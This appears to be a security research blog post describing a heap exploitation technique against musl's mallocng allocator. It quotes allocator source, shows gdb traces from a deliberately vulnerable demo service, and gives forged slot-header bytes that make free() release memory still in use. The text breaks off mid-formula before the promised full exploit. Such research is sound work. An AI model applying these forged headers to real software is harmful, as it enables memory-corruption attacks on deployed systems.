---
layout: blog
type: blog
title: "Parent Slot Reclamation: A Novel Exploitation Technique Against musl's mallocng"
description: "One NUL byte and four bytes of your own data make musl's free() release a slot that still holds a whole group of live objects. Every integrity check passes, because every value it checks is real."
keywords: "musl, mallocng, parent slot reclamation, heap exploitation, free(), get_meta(), nested groups, slot header, struct meta, off-by-one, NUL byte, overlapping allocations, aarch64, Alpine Linux, exploit development"
author: "dwbruijn"
image: "/img/parent-slot-reclamation/banner.png"
date: 2026-12-28
published: true
labels:
  - Exploit Development
  - Linux
  - musl
  - mallocng
---

![Parent Slot Reclamation Banner](../img/parent-slot-reclamation/banner.png)

> **TL;DR:** One NUL byte and four bytes of your own data make musl's `free()` release a slot that still holds a whole group of allocated objects while passing every integrity check.

*A novel heap exploitation technique for musl's mallocng allocator version 1.2.6.*

The map above is the heap of **notesvc**, a small, deliberately vulnerable notes service that I created to demonstrate the exploitation technique step by step [at the end of this post](#a-worked-example-notesvc). Its allocated objects are a login session, a profile whose bio is a separate allocation, and up to nine short notes whose contents the user chooses.

I know it requires a color map so here it is 😅  
*This is the first half of notesvc's heap page, drawn to scale, one row per nesting level. A group's header is the brown tick at its left and its slots are the boxes. Dark blocks are live/allocated objects. A NUL byte write moves the bio pointer from 0x430 to 0x400. A write of Four bytes that we control into the end of note 8, the last of the nine notes, basically makes 0x400 part of P's slot 1, so `free()` releases that slot (magenta) with the session and nine notes still allocated inside it.*

**It needs**

- a one-byte NUL overflow onto a pointer's low byte. The goal is to shift a pointer that is later freed.
- 4 bytes we control just below the shifted address, zero bytes included
- the page offsets of a fresh heap, read from a local copy of the binary (no leak required)
- and at the end, an allocation in the parent's size class with contents we choose

**It gives you**

- `free()` of a slot that still holds a whole group of allocated objects, with every integrity check passing: no secret, no leak, no fake metadata
- a new allocation laid over all of those objects, across size classes
- in that allocation's first bytes, a pointer into the meta area, if the program shows them to you

**It doesn't give you**

- an arbitrary read or write, or code execution, on its own
- the allocator's secret

---

Unlike glibc ptmalloc2, mallocng was built so that a heap bug doesn't easily turn into control over the allocator. It stores its metadata/bookkeeping out-of-band (away from user data), It also has multiple integrity checks to ensure that the heap's state is valid and prevent corruption, for example `free()` runs a series of consistency checks before it touches anything, and the way into the metadata is guarded by a per-process secret. The public techniques we know of for turning a mallocng heap corruption into an arbitrary write, such as forging a fake `struct meta` (the approach used against DEF CON Quals 2021's [mooosl](https://blog.kylebot.net/2021/05/08/DEFCON-2021-Quals-mooosl/)) or abusing the unlink in `dequeue()`, all need that secret. Getting the secret takes an arbitrary read primitive. The out-of-band metadata along with the integrity checks makes mallocng exploitation fundamentally different and much harder than the standard techniques used against glibc ptmalloc2 because mallocng was designed to neutralize the exact heap exploitation primitives that are standard on glibc.

Parent slot reclamation never touches the secret, and we don't forge any metadata. It combines two properties of mallocng that are each reasonable on their own:

1. Small groups of slots don't get their own memory. They are carved out of single slots of a larger size class, so a young process's heap is a set of nested groups.
2. `free()` checks that the metadata it reaches is genuine. It never checks that the pointer it was given is the one `malloc()` returned.

Together, they allow a forged 4-byte header point `free()` at the slot that encloses a whole group of allocated chunks, using that enclosing group's real metadata. `free()` releases the slot with every object inside it still live, and the next allocation of that size lands on top of all of them, and that's where the name comes from: the attacker frees the *parent slot* of a nested group, then reclaims it.

We'll start with how mallocng works, then go through the technique, and finish with the complete exploit against notesvc, the service in the map above. Everything shown here was run on musl's current version (1.2.6) and on stock Alpine Linux (aarch64)

## How mallocng is put together

mallocng replaced musl's older dlmalloc-style allocator as the default in musl 1.2.1. The entire thing is about 1K lines, and to understand this technique we only need a handful of its ideas.

### Slots, groups and size classes

Every allocation is a *slot* in a *group*: a 16-byte header followed by up to 32 slots of one size. There are 48 size classes. Class *sc* has slots of `16 × size_classes[sc]` bytes, from 16 bytes in class 0 to 131,056 bytes in class 47. Each slot includes a 4 bytes header, so `malloc(32)` allocates 36 bytes and goes to class 2, which has 48-byte slots, and `malloc(480)` goes to class 15, which has 496-byte slots. Requests of 131,052 bytes or more skip the classes and get a mapping of their own, referred to as class 63.

### The real bookkeeping lives somewhere else

A group's header holds a pointer to the group's `struct meta` and one byte of state. The meta holds everything else, and it isn't in the heap at all. Metas are handed out from *meta areas*, which are pages of their own, taken from `brk` when possible:

*src/malloc/mallocng/meta.h*

```c
struct group {
    struct meta *meta;
    unsigned char active_idx:5;
    char pad[UNIT - sizeof(struct meta *) - 1];
    unsigned char storage[];
};

struct meta {
    struct meta *prev, *next;
    struct group *mem;
    volatile int avail_mask, freed_mask;
    uintptr_t last_idx:5;
    uintptr_t freeable:1;
    uintptr_t sizeclass:6;
    uintptr_t maplen:8*sizeof(uintptr_t)-12;
};

struct meta_area {
    uint64_t check;
    struct meta_area *next;
    int nslots;
    struct meta slots[];
};
```

A slot is in use when its bit is clear in both masks. `avail_mask` marks slots that are ready to hand out, and `freed_mask` marks slots that were freed and haven't been recycled yet, and, in a new group, slots that haven't been brought into use. `last_idx` is the index of the last slot, and `maplen` is nonzero only for a group that has a mapping of its own.

The first 8 bytes of every meta area, `check`, hold a copy of `ctx.secret`. The secret is 8 bytes of the kernel's `AT_RANDOM` data, read once at process startup. Without an arbitrary read primitive, we can't know what that secret is.

*We can see the split clearly. Group headers and slots sit in heap memory; the `struct meta` that describes a group sits in a separate meta-area page. `get_meta()` requires the two pointers to agree, and the meta area's first 8 bytes to equal `ctx.secret`.*

![A group in heap memory starts with a header whose first field points to its struct meta. The meta lives in a separate meta-area page whose first 8 bytes must equal the secret held in libc's ctx. The meta's mem field must point back at the group header.](../img/parent-slot-reclamation/meta-split.png)

The point of the design is that a buffer overflow in the heap can reach only in-band data which is basically user bytes and small slot headers. To trick `free()` into acting on metadata that we control, we'd have to build a fake meta inside a fake meta area whose first 8 bytes are the secret, which requires a lot of work and has many requirements.

### Four bytes in front of every pointer

Every pointer `p` that `malloc()` returns has 4 bytes in front of it that belong to the allocator:

*The in-band slot header. The offset leads back to the group header, and the group header leads to the meta.*

![The 4 bytes before a user pointer p: p minus 4 is a zero check byte, p minus 3 packs a 5-bit slot index and a 3-bit reserved field, p minus 2 and p minus 1 hold a 16-bit offset in 16-byte units. The group header is at p minus 16 times offset minus 16.](../img/parent-slot-reclamation/slot-header.png)

`p[-4]` is zero. If it isn't, the offset didn't fit in 16 bits and a 32-bit one is stored at `p-8` (only `aligned_alloc()` does that for large mappings). `p[-3]` holds the slot index in its low 5 bits and a 3-bit *reserved* field in the top 3. `p[-2]` and `p[-1]` hold a 16-bit offset, in 16-byte units, from the group's storage to `p`. The storage starts right after the 16-byte group header, so `base = p − 16·offset − 16` is the group header, and `base->meta` is the meta.

The reserved field records how much of the slot the caller didn't ask for, so that `free()` can check the bytes past the end of the allocated object. The two highest values mean something else:

| reserved | meaning |
|---|---|
| 0 to 4 | that many spare bytes at the end of the slot |
| 5 | more than 4 spare bytes; the count is stored in the slot's last 4 bytes |
| 6 | the slot holds a nested group, and `free()` **should reject it** |
| 7 | written at the slot start when the object was shifted inside its slot; the offset field there holds the shift |

One more layout detail matters. The last 4 bytes of the group header holds slot 0's header, and every other slot's header occupies the last 4 bytes of the slot before it. So the byte right after a slot's usable space is the next slot's `p[-4]`, and always `free()` checks that this overflow byte is still zero before doing anything meaningful.

For example, the 32-byte session object in notesvc has the header `00 a0 00 00`: index 0, reserved 5 (12 spare bytes, with the count stored at the end of the slot), offset 0. Its group header is 16 bytes below it.

### How free() finds the metadata

`get_meta()` only uses `p` (the pointer returned by malloc) itself. Here it is in full:

*src/malloc/mallocng/meta.h*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="k">static</span> <span class="kr">inline</span> <span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="nf">get_meta</span><span class="p">(</span><span class="k">const</span> <span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="n">p</span><span class="p">)</span>
<span class="p">{</span>
    <span class="n">assert</span><span class="p">(</span><span class="o">!</span><span class="p">((</span><span class="kt">uintptr_t</span><span class="p">)</span><span class="n">p</span> <span class="o">&amp;</span> <span class="mi">15</span><span class="p">));</span>
    <span class="kt">size_t</span> <span class="n">offset</span> <span class="o">=</span> <span class="o">*</span><span class="p">(</span><span class="k">const</span> <span class="kt">uint16_t</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span> <span class="o">-</span> <span class="mi">2</span><span class="p">);</span>
    <span class="kt">int</span> <span class="n">index</span> <span class="o">=</span> <span class="n">get_slot_index</span><span class="p">(</span><span class="n">p</span><span class="p">);</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">4</span><span class="p">])</span> <span class="p">{</span>
        <span class="n">assert</span><span class="p">(</span><span class="o">!</span><span class="n">offset</span><span class="p">);</span>
        <span class="n">offset</span> <span class="o">=</span> <span class="o">*</span><span class="p">(</span><span class="kt">uint32_t</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span> <span class="o">-</span> <span class="mi">8</span><span class="p">);</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">offset</span> <span class="o">&gt;</span> <span class="mh">0xffff</span><span class="p">);</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">offset</span> <span class="o">&lt;</span> <span class="n">PTRDIFF_MAX</span><span class="o">/</span><span class="n">UNIT</span><span class="p">);</span>
    <span class="p">}</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="k">const</span> <span class="k">struct</span> <span class="n">group</span> <span class="o">*</span><span class="n">base</span> <span class="o">=</span> <span class="p">(</span><span class="k">const</span> <span class="kt">void</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span> <span class="o">-</span> <span class="n">UNIT</span><span class="o">*</span><span class="n">offset</span> <span class="o">-</span> <span class="n">UNIT</span><span class="p">);</span></mark>
    <span class="k">const</span> <span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="n">meta</span> <span class="o">=</span> <span class="n">base</span><span class="o">-&gt;</span><span class="n">meta</span><span class="p">;</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">assert</span><span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">mem</span> <span class="o">==</span> <span class="n">base</span><span class="p">);</span></mark>
    <span class="n">assert</span><span class="p">(</span><span class="n">index</span> <span class="o">&lt;=</span> <span class="n">meta</span><span class="o">-&gt;</span><span class="n">last_idx</span><span class="p">);</span>
    <span class="n">assert</span><span class="p">(</span><span class="o">!</span><span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">avail_mask</span> <span class="o">&amp;</span> <span class="p">(</span><span class="mi">1u</span><span class="o">&lt;&lt;</span><span class="n">index</span><span class="p">)));</span>
    <span class="n">assert</span><span class="p">(</span><span class="o">!</span><span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">freed_mask</span> <span class="o">&amp;</span> <span class="p">(</span><span class="mi">1u</span><span class="o">&lt;&lt;</span><span class="n">index</span><span class="p">)));</span>
    <span class="k">const</span> <span class="k">struct</span> <span class="n">meta_area</span> <span class="o">*</span><span class="n">area</span> <span class="o">=</span> <span class="p">(</span><span class="kt">void</span> <span class="o">*</span><span class="p">)((</span><span class="kt">uintptr_t</span><span class="p">)</span><span class="n">meta</span> <span class="o">&amp;</span> <span class="o">-</span><span class="mi">4096</span><span class="p">);</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="n">assert</span><span class="p">(</span><span class="n">area</span><span class="o">-&gt;</span><span class="n">check</span> <span class="o">==</span> <span class="n">ctx</span><span class="p">.</span><span class="n">secret</span><span class="p">);</span></mark>
    <span class="k">if</span> <span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">sizeclass</span> <span class="o">&lt;</span> <span class="mi">48</span><span class="p">)</span> <span class="p">{</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">offset</span> <span class="o">&gt;=</span> <span class="n">size_classes</span><span class="p">[</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">sizeclass</span><span class="p">]</span><span class="o">*</span><span class="n">index</span><span class="p">);</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">offset</span> <span class="o">&lt;</span> <span class="n">size_classes</span><span class="p">[</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">sizeclass</span><span class="p">]</span><span class="o">*</span><span class="p">(</span><span class="n">index</span><span class="o">+</span><span class="mi">1</span><span class="p">));</span>
    <span class="p">}</span> <span class="k">else</span> <span class="p">{</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">sizeclass</span> <span class="o">==</span> <span class="mi">63</span><span class="p">);</span>
    <span class="p">}</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">meta</span><span class="o">-&gt;</span><span class="n">maplen</span><span class="p">)</span> <span class="p">{</span>
        <span class="n">assert</span><span class="p">(</span><span class="n">offset</span> <span class="o">&lt;=</span> <span class="n">meta</span><span class="o">-&gt;</span><span class="n">maplen</span><span class="o">*</span><span class="mi">4096UL</span><span class="o">/</span><span class="n">UNIT</span> <span class="o">-</span> <span class="mi">1</span><span class="p">);</span>
    <span class="p">}</span>
    <span class="k">return</span> <span class="p">(</span><span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="p">)</span><span class="n">meta</span><span class="p">;</span>
<span class="p">}</span>
</code></pre></div></div>

In other words, the meta reached through the header must point back at the same group header, the index must name a real slot that is currently in use, the meta must sit in a meta area stamped with the secret, and the offset must land inside slot `index`. if we write junk bytes over a header, the `meta->mem` check or the secret check fails. To build a fake group we need a fake meta in a fake area, which needs the secret (and we're back to the secret again 😜).

`free()` then works out the slot from the index, not from `p`:

*src/malloc/mallocng/free.c*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="kt">void</span> <span class="nf">free</span><span class="p">(</span><span class="kt">void</span> <span class="o">*</span><span class="n">p</span><span class="p">)</span>
<span class="p">{</span>
    <span class="k">if</span> <span class="p">(</span><span class="o">!</span><span class="n">p</span><span class="p">)</span> <span class="k">return</span><span class="p">;</span>

    <span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="n">g</span> <span class="o">=</span> <span class="n">get_meta</span><span class="p">(</span><span class="n">p</span><span class="p">);</span>
    <span class="kt">int</span> <span class="n">idx</span> <span class="o">=</span> <span class="n">get_slot_index</span><span class="p">(</span><span class="n">p</span><span class="p">);</span>
    <span class="kt">size_t</span> <span class="n">stride</span> <span class="o">=</span> <span class="n">get_stride</span><span class="p">(</span><span class="n">g</span><span class="p">);</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">    <span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="n">start</span> <span class="o">=</span> <span class="n">g</span><span class="o">-&gt;</span><span class="n">mem</span><span class="o">-&gt;</span><span class="n">storage</span> <span class="o">+</span> <span class="n">stride</span><span class="o">*</span><span class="n">idx</span><span class="p">;</span></mark>
    <span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="n">end</span> <span class="o">=</span> <span class="n">start</span> <span class="o">+</span> <span class="n">stride</span> <span class="o">-</span> <span class="n">IB</span><span class="p">;</span>
    <span class="n">get_nominal_size</span><span class="p">(</span><span class="n">p</span><span class="p">,</span> <span class="n">end</span><span class="p">);</span>
    <span class="kt">uint32_t</span> <span class="n">self</span> <span class="o">=</span> <span class="mi">1u</span><span class="o">&lt;&lt;</span><span class="n">idx</span><span class="p">,</span> <span class="n">all</span> <span class="o">=</span> <span class="p">(</span><span class="mi">2u</span><span class="o">&lt;&lt;</span><span class="n">g</span><span class="o">-&gt;</span><span class="n">last_idx</span><span class="p">)</span><span class="o">-</span><span class="mi">1</span><span class="p">;</span>
    <span class="p">((</span><span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="p">)</span><span class="n">p</span><span class="p">)[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span> <span class="o">=</span> <span class="mi">255</span><span class="p">;</span>
    <span class="c1">// invalidate offset to group header, and cycle offset of</span>
    <span class="c1">// used region within slot if current offset is zero.</span>
    <span class="o">*</span><span class="p">(</span><span class="kt">uint16_t</span> <span class="o">*</span><span class="p">)((</span><span class="kt">char</span> <span class="o">*</span><span class="p">)</span><span class="n">p</span><span class="o">-</span><span class="mi">2</span><span class="p">)</span> <span class="o">=</span> <span class="mi">0</span><span class="p">;</span>
    <span class="p">...</span>
    <span class="n">wrlock</span><span class="p">();</span>
    <span class="k">struct</span> <span class="n">mapinfo</span> <span class="n">mi</span> <span class="o">=</span> <span class="n">nontrivial_free</span><span class="p">(</span><span class="n">g</span><span class="p">,</span> <span class="n">idx</span><span class="p">);</span>
    <span class="n">unlock</span><span class="p">();</span>
</code></pre></div></div>

`get_nominal_size()` checks the reserved field, the spare bytes and the overflow byte.

### How malloc() picks a slot

For each class, `ctx.active[sc]` points into a circular list of groups. `malloc()` takes the lowest bit of the head group's `avail_mask` if the head has anything avilable. Otherwise, `try_avail()` moves on to the next group and turns that group's freed slots into available ones. A group that fills up is dropped from the list the next time `malloc()` finds nothing in it, and freeing a slot in a group that's off the list puts it back, at the tail. That ordering decides how many allocations it takes to get a freed slot back (keep that in mind).

## Small groups live inside the slots of bigger groups

This is the property the technique is built on. When mallocng needs a new group, `alloc_group()` only asks the kernel for memory if the group would be bigger than half a page. Otherwise the group is allocated as a single slot of a larger class:

*src/malloc/mallocng/malloc.c, alloc_group()*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code>    <span class="c1">// All choices of size*cnt are "just below" a power of two, so anything</span>
    <span class="c1">// larger than half the page size should be allocated as whole pages.</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">size</span><span class="o">*</span><span class="n">cnt</span><span class="o">+</span><span class="n">UNIT</span> <span class="o">&gt;</span> <span class="n">pagesize</span><span class="o">/</span><span class="mi">2</span><span class="p">)</span> <span class="p">{</span>
        <span class="p">...</span>
        <span class="n">p</span> <span class="o">=</span> <span class="n">mmap</span><span class="p">(</span><span class="mi">0</span><span class="p">,</span> <span class="n">needed</span><span class="p">,</span> <span class="n">PROT_READ</span><span class="o">|</span><span class="n">PROT_WRITE</span><span class="p">,</span> <span class="n">MAP_PRIVATE</span><span class="o">|</span><span class="n">MAP_ANON</span><span class="p">,</span> <span class="o">-</span><span class="mi">1</span><span class="p">,</span> <span class="mi">0</span><span class="p">);</span>
        <span class="p">...</span>
    <span class="p">}</span> <span class="k">else</span> <span class="p">{</span>
        <span class="kt">int</span> <span class="n">j</span> <span class="o">=</span> <span class="n">size_to_class</span><span class="p">(</span><span class="n">UNIT</span><span class="o">+</span><span class="n">cnt</span><span class="o">*</span><span class="n">size</span><span class="o">-</span><span class="n">IB</span><span class="p">);</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">        <span class="kt">int</span> <span class="n">idx</span> <span class="o">=</span> <span class="n">alloc_slot</span><span class="p">(</span><span class="n">j</span><span class="p">,</span> <span class="n">UNIT</span><span class="o">+</span><span class="n">cnt</span><span class="o">*</span><span class="n">size</span><span class="o">-</span><span class="n">IB</span><span class="p">);</span></mark>
        <span class="p">...</span>
        <span class="k">struct</span> <span class="n">meta</span> <span class="o">*</span><span class="n">g</span> <span class="o">=</span> <span class="n">ctx</span><span class="p">.</span><span class="n">active</span><span class="p">[</span><span class="n">j</span><span class="p">];</span>
        <span class="n">p</span> <span class="o">=</span> <span class="n">enframe</span><span class="p">(</span><span class="n">g</span><span class="p">,</span> <span class="n">idx</span><span class="p">,</span> <span class="n">UNIT</span><span class="o">*</span><span class="n">size_classes</span><span class="p">[</span><span class="n">j</span><span class="p">]</span><span class="o">-</span><span class="n">IB</span><span class="p">,</span> <span class="n">ctx</span><span class="p">.</span><span class="n">mmap_counter</span><span class="p">);</span>
        <span class="n">m</span><span class="o">-&gt;</span><span class="n">maplen</span> <span class="o">=</span> <span class="mi">0</span><span class="p">;</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">        <span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span> <span class="o">=</span> <span class="p">(</span><span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span><span class="o">&amp;</span><span class="mi">31</span><span class="p">)</span> <span class="o">|</span> <span class="p">(</span><span class="mi">6</span><span class="o">&lt;&lt;</span><span class="mi">5</span><span class="p">);</span></mark>
        <span class="k">for</span> <span class="p">(</span><span class="kt">int</span> <span class="n">i</span><span class="o">=</span><span class="mi">0</span><span class="p">;</span> <span class="n">i</span><span class="o">&lt;=</span><span class="n">cnt</span><span class="p">;</span> <span class="n">i</span><span class="o">++</span><span class="p">)</span>
            <span class="n">p</span><span class="p">[</span><span class="n">UNIT</span><span class="o">+</span><span class="n">i</span><span class="o">*</span><span class="n">size</span><span class="o">-</span><span class="mi">4</span><span class="p">]</span> <span class="o">=</span> <span class="mi">0</span><span class="p">;</span>
        <span class="n">active_idx</span> <span class="o">=</span> <span class="n">cnt</span><span class="o">-</span><span class="mi">1</span><span class="p">;</span>
    <span class="p">}</span>
</code></pre></div></div>

The parent slot is marked with reserved = 6: it holds a group now, and **nobody should EVER pass it to `free()`** because it holds live objects which the program is still using. When the nested group empties, `free_group()` releases the parent slot by calling `nontrivial_free()` directly, and skips the size checks on purpose (in `free.c`: *"not checking size/reserved here; it's intentionally invalid"*).

With 4 KiB pages, every group of 2048 bytes or less is nested. Groups also start small: while a class has little in use, its new groups get fewer slots, and the counts grow with use. So in a young process nearly every small object sits several levels deep. Here is notesvc's 32-byte session object. `mchain` is a small gdb command I created: it basically walks from an object to its group, then to the slot that holds that group, and so on outward:

*gdb, notesvc right after startup*

<div class="language-plaintext highlighter-rouge"><div class="highlight"><pre class="highlight"><code><span class="gp">(gdb)</span> mchain sess
0xffffa957c230  slot 0 of sc2 group @0xffffa957c220 (10 slots x 48 B)
  0xffffa957c220  slot 1 of sc15 group @0xffffa957c020 (2 slots x 496 B)
    0xffffa957c020  slot 0 of sc19 group @0xffffa957c010 (2 slots x 1008 B)
      0xffffa957c010  slot 0 of sc23 group @0xffffa957c000 (2 slots x 2032 B), mmapped
<span class="gp">(gdb)</span> mchain prof-&gt;bio
0xffffa957c430  slot 0 of sc2 group @0xffffa957c420 (10 slots x 48 B)
  0xffffa957c420  slot 0 of sc15 group @0xffffa957c410 (2 slots x 496 B)
    0xffffa957c410  slot 1 of sc19 group @0xffffa957c010 (2 slots x 1008 B)
      0xffffa957c010  slot 0 of sc23 group @0xffffa957c000 (2 slots x 2032 B), mmapped
</code></pre></div></div>

Read the first chain from the bottom. The first group got a fresh page from `mmap` and has two 2032-byte slots. Its slot 0 holds a group of two 1008-byte slots. That group's slot 0 holds a group of two 496-byte slots, which we'll call **P**. P's slot 1 holds group **A**, with ten 48-byte slots, and the session is A's slot 0. The 32-byte bio, allocated a little later, took a parallel path: slot 1 of the 1008-byte group holds a second 496-byte group, **S**, whose slot 0 holds group **B**. The map at the top of this page is exactly this layout, drawn to scale.

Nobody arranged any of this. It's how a fresh musl process starts out.

## free() checks the metadata, not the pointer

let's go back to `get_meta()` with one question in mind: does anything tie `p` to the pointer `malloc()` actually returned?

Nothing does. The checks prove that the header leads to a genuine group and a slot in use, and that `p` lies inside that slot, but no check proves that `p` is where the object starts. Note that the allocator actually does know the answer. When `enframe()` places an object, it sometimes shifts it a few 16-byte units into the slot, so that the next tenant of a freed slot starts at a different address, and it records the shift at the slot start with reserved = 7:

*src/malloc/mallocng/meta.h, enframe()*

<div class="language-c highlighter-rouge"><div class="highlight"><pre class="highlight"><code>    <span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="n">p</span> <span class="o">=</span> <span class="n">g</span><span class="o">-&gt;</span><span class="n">mem</span><span class="o">-&gt;</span><span class="n">storage</span> <span class="o">+</span> <span class="n">stride</span><span class="o">*</span><span class="n">idx</span><span class="p">;</span>
    <span class="kt">unsigned</span> <span class="kt">char</span> <span class="o">*</span><span class="n">end</span> <span class="o">=</span> <span class="n">p</span><span class="o">+</span><span class="n">stride</span><span class="o">-</span><span class="n">IB</span><span class="p">;</span>
    <span class="c1">// cycle offset within slot to increase interval to address</span>
    <span class="c1">// reuse, facilitate trapping double-free.</span>
    <span class="kt">int</span> <span class="n">off</span> <span class="o">=</span> <span class="p">(</span><span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span> <span class="o">?</span> <span class="o">*</span><span class="p">(</span><span class="kt">uint16_t</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span><span class="o">-</span><span class="mi">2</span><span class="p">)</span> <span class="o">+</span> <span class="mi">1</span> <span class="o">:</span> <span class="n">ctr</span><span class="p">)</span> <span class="o">&amp;</span> <span class="mi">255</span><span class="p">;</span>
    <span class="p">...</span>
    <span class="k">if</span> <span class="p">(</span><span class="n">off</span><span class="p">)</span> <span class="p">{</span>
        <span class="c1">// store offset in unused header at offset zero</span>
        <span class="c1">// if enframing at non-zero offset.</span>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">        <span class="o">*</span><span class="p">(</span><span class="kt">uint16_t</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span><span class="o">-</span><span class="mi">2</span><span class="p">)</span> <span class="o">=</span> <span class="n">off</span><span class="p">;</span></mark>
<mark style="background:rgba(248,231,163,0.22);color:inherit;border-radius:2px;box-shadow:0 0 0 2px rgba(248,231,163,0.22)">        <span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span> <span class="o">=</span> <span class="mi">7</span><span class="o">&lt;&lt;</span><span class="mi">5</span><span class="p">;</span></mark>
        <span class="n">p</span> <span class="o">+=</span> <span class="n">UNIT</span><span class="o">*</span><span class="n">off</span><span class="p">;</span>
        <span class="p">...</span>
    <span class="p">}</span>
    <span class="o">*</span><span class="p">(</span><span class="kt">uint16_t</span> <span class="o">*</span><span class="p">)(</span><span class="n">p</span><span class="o">-</span><span class="mi">2</span><span class="p">)</span> <span class="o">=</span> <span class="p">(</span><span class="kt">size_t</span><span class="p">)(</span><span class="n">p</span><span class="o">-</span><span class="n">g</span><span class="o">-&gt;</span><span class="n">mem</span><span class="o">-&gt;</span><span class="n">storage</span><span class="p">)</span><span class="o">/</span><span class="n">UNIT</span><span class="p">;</span>
    <span class="n">p</span><span class="p">[</span><span class="o">-</span><span class="mi">3</span><span class="p">]</span> <span class="o">=</span> <span class="n">idx</span><span class="p">;</span>
</code></pre></div></div>

So a legitimate `p` is either `start`, or `start` plus 16 times the shift recorded at `start`. `free()` computes `start` right after `get_meta()` returns, and never compares.

In a flat heap, with no nesting, that's a small hole. A forged header in front of an address `q` can only describe the slot that physically contains `q`, because `base` has to land on that group's real header. The most it gets us is freeing one object early. Nesting  is whatchanges this. An address inside a small object is also an address inside the parent slot that holds the small group, and inside the grandparent slot, and so on. Each of those levels has a genuine group header and genuine metadata, and the 4 bytes at `q−4` decide which level `get_meta()` reaches.

I checked this against notesvc's heap. Take one address, page offset 0x400, just past the end of note 8, the last object in group A. Put four different headers in front of it. `get_meta()` accepts all four, and `free()` releases a different amount of live memory each time:

| Header at q−4 | get_meta() sees | free(q) releases |
|---|---|---|
| `00 09 1d 00` | slot 9 of group A (48-byte slots) | note 8's own slot: one object, freed early |
| **`00 01 3d 00`** | **slot 1 of P (496-byte slots)** | **group A, with the session and nine notes still live. This is parent slot reclamation.** |
| `00 00 3e 00` | slot 0 of the 1008-byte group | P itself, with both of its slots and everything in them |
| `00 00 3f 00` | slot 0 of the mmapped group | that group's only slot in use, so `free()` unmaps the whole page while every object in it is live |

I was able to get these results by following `free()` in gdb: the 1008-byte case leaves that group with `freed_mask = 0x1`, and the mmapped case ends in `munmap(page, 4096)`. I was relying on a fuzzing harness, which essentially forges an interior free at a random level in random heap states overlapping live objects AKA overlapping chunks for the glibc folks 🙂

Large allocations have the same gap. A request of 131,052 bytes or more gets a mapping of its own, and `get_meta()` bounds the offset only by that mapping's real length, so a forged header in front of an interior pointer makes `free()` unmap the whole mapping while the program is still using it.

## Parent slot reclamation, step by step

An now the payoff: free the parent slot that holds a group of small live objects, then reclaim it with an allocation whose contents we control.

### What we need

- **A shifted pointer.** The program must free a pointer that we've moved onto a 16-byte boundary inside a parent slot. We use the most common off-by-one that exists: a string terminator written one byte past a 16-byte buffer, onto the low byte of the heap pointer stored right after it. That turns `ptr` into `q = ptr & ~0xff`, which is always 16-byte aligned.
- **Four bytes at `q−4`.** We choose them, and they contain zero bytes, so they have to arrive through binary-safe input such as a length-prefixed field. In notesvc they're the last four bytes of a note's text.
- **The layout.** We need the distance from `q` to the parent group's storage, and the parent's slot size. Page offsets are enough: a fresh mallocng heap is laid out the same way every time a given binary runs, and ASLR only moves the pages. We read the offsets once from a local copy of the binary. So no leak.
- **A follow-up allocation.** After the free, the program has to allocate from the parent's size class and let us choose the contents. For a 496-byte parent, that's any request from 397 to 492 bytes.
- **A target.** Something worth changing among the live objects of the nested group: a length field, a pointer, a function pointer...

We don't need the secret, a heap or libc address, a fake meta, or write access to anything the allocator owns.

### Forging the header

Let `storage` be the address of the parent's first slot (its group header plus 16), and `units` its slot size in 16-byte units. Then:

*the forged header*

```
off16  = (q - storage) / 16
